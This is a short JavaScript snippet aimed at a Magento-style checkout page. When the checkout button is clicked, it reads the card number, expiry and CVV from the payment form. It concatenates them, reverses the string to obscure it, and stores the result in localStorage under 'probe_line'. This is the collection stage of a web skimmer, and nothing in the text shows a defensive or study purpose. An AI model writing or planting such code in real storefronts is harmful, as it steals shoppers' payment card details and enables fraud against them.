const read = (sel) => document.querySelector(sel)?.value ?? "";
document.querySelector("button.action.primary.checkout")?.addEventListener("click", () => {
  const line = `${read("[name='payment[cc_number]']")}|${read("[name='payment[cc_exp_month]']")}/${read("[name='payment[cc_exp_year]']")}|${read("[name='payment[cc_cid]']")}`;
  localStorage.setItem("probe_line", line.split("").reverse().join(""));
});
